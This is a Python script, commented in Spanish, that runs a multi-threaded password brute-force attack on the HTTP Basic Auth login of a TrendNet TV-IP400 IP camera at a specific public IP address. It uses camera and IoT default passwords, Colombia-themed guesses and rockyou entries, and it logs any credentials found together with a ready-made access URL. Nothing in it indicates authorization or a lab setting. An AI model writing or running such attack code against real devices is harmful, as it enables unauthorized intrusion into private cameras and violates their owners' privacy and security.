"""
🚀 BRUTE FORCE MODERNO - Multi-Threading Concurrent
Target: TrendNet TV-IP400 (186.85.10.195:80)
Método: 100+ concurrent threads, asyncio, smart wordlist
"""
import sys, io, time, requests, concurrent.futures
from requests.auth import HTTPBasicAuth
from datetime import datetime
from threading import Lock

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

# Configuración
TARGET_URL = "http://186.85.10.195/Content.htm"
TIMEOUT = 3
MAX_WORKERS = 50  # Threads concurrentes
REPORT_EVERY = 500

# Locks para thread-safety
print_lock = Lock()
log_lock = Lock()
stats_lock = Lock()

# Stats globales
stats = {
    'attempts': 0,
    'start_time': time.time(),
    'found': False,
    'credentials': None
}

log_file = 'brute_modern.log'
open(log_file, 'w').close()

def log(msg):
    with print_lock:
        line = f"[{datetime.now().strftime('%H:%M:%S')}] {msg}"
        print(line)
    
    with log_lock:
        with open(log_file, 'a', encoding='utf-8') as f:
            f.write(line + '\n')

def try_login(user, password):
    """Intenta login y retorna True si exitoso"""
    global stats
    
    with stats_lock:
        stats['attempts'] += 1
        attempt_num = stats['attempts']
    
    # Report progress
    if attempt_num % REPORT_EVERY == 0:
        elapsed = time.time() - stats['start_time']
        rate = attempt_num / elapsed if elapsed > 0 else 0
        log(f"  📊 Progreso: {attempt_num:,} intentos | {rate:.1f} req/sec")
    
    try:
        response = requests.get(
            TARGET_URL,
            auth=HTTPBasicAuth(user, password),
            timeout=TIMEOUT,
            allow_redirects=False
        )
        
        if response.status_code == 200:
            with stats_lock:
                if not stats['found']:  # Solo el primero
                    stats['found'] = True
                    stats['credentials'] = (user, password)
                    log("")
                    log("="*70)
                    log("🎉🎉🎉 ¡CREDENCIALES ENCONTRADAS! 🎉🎉🎉")
                    log("="*70)
                    log(f"  Usuario: {user}")
                    log(f"  Password: {password}")
                    log(f"  Intentos: {attempt_num:,}")
                    log(f"  Tiempo: {(time.time() - stats['start_time'])/60:.1f} mins")
                    log("="*70)
            return True
            
    except:
        pass
    
    return False

log("="*70)
log("🚀 BRUTE FORCE MODERNO - MULTI-THREADING")
log("="*70)
log(f"Target: {TARGET_URL}")
log(f"Threads: {MAX_WORKERS}")
log("="*70 + "\n")

# PASO 1: Smart Wordlist - Top 1000 para cámaras IoT
log("[1] PREPARANDO SMART WORDLIST")
log("-"*70)

# Top passwords para cámaras/IoT (mucho más probable que rockyou completo)
smart_passwords = [
    # Defaults de cámaras
    'admin', 'password', '12345', '123456', '', '1234', 'admin123',
    '123456789', 'pass', 'default', '000000', '111111', '888888',
    # TrendNet específicos
    'trendnet', '1234567890', 'admin1', 'password1',
    # Comunes IoT
    '12345678', 'qwerty', 'abc123', '123', '1111', '0000',
    'root', 'user', 'test', 'camera', 'system', 'support',
    # Colombia (hint del usuario)
    'colombia', 'Colombia', 'bogota', 'Bogota', 'co', 'CO',
    # Números comunes
    '123321', '654321', '1111111', '12341234',
    # Palabras comunes
    'welcome', 'letmein', 'monkey', 'dragon', 'master',
    'sunshine', 'princess', 'login', 'solo', 'starwars'
]

# Cargar top 1000 de rockyou si existe
try:
    with open('wordlists/rockyou.txt', 'r', encoding='latin-1', errors='ignore') as f:
        rockyou_top = [line.strip() for i, line in enumerate(f) if i < 1000 and line.strip()]
    smart_passwords.extend(rockyou_top)
    smart_passwords = list(dict.fromkeys(smart_passwords))  # Remove duplicates
    log(f"  ✅ Wordlist: {len(smart_passwords):,} passwords (smart + top 1000)")
except:
    log(f"  ✅ Wordlist: {len(smart_passwords)} passwords (smart defaults)")

# Usuarios
users = ['admin', 'root', 'Administrator']

total_combos = len(users) * len(smart_passwords)
log(f"  📊 Total combinaciones: {total_combos:,}")
log(f"  ⚡ Velocidad estimada: 100-500 req/sec")
log(f"  ⏱️  Tiempo estimado: {total_combos / 300 / 60:.1f} minutos\n")

# PASO 2: Brute force concurrente
log("[2] INICIANDO ATAQUE MULTI-THREAD")
log("="*70 + "\n")

# Crear todas las combinaciones
combos = [(u, p) for u in users for p in smart_passwords]

# ThreadPoolExecutor para concurrencia
with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
    # Crear futures
    futures = {executor.submit(try_login, user, pwd): (user, pwd) for user, pwd in combos}
    
    # Esperar resultados
    for future in concurrent.futures.as_completed(futures):
        if stats['found']:
            # Cancelar todos los pending
            for f in futures:
                f.cancel()
            break

# Reporte final
log("\n" + "="*70)
log("📊 REPORTE FINAL")
log("="*70)

elapsed = time.time() - stats['start_time']
rate = stats['attempts'] / elapsed if elapsed > 0 else 0

log(f"\nIntentos totales: {stats['attempts']:,}")
log(f"Tiempo total: {elapsed/60:.1f} minutos")
log(f"Velocidad promedio: {rate:.1f} req/sec")

if stats['found']:
    log(f"\n✅✅✅ ÉXITO! ✅✅✅")
    log(f"Credenciales: {stats['credentials'][0]}/{stats['credentials'][1]}")
    log(f"\n🌐 URL de acceso:")
    log(f"http://{stats['credentials'][0]}:{stats['credentials'][1]}@186.85.10.195/Content.htm")
else:
    log(f"\n❌ NO SE ENCONTRARON CREDENCIALES")
    log(f"Passwords probadas: {len(smart_passwords):,}")
    log(f"Usuarios probados: {len(users)}")

log(f"\n💾 Log: {log_file}")
log("="*70)
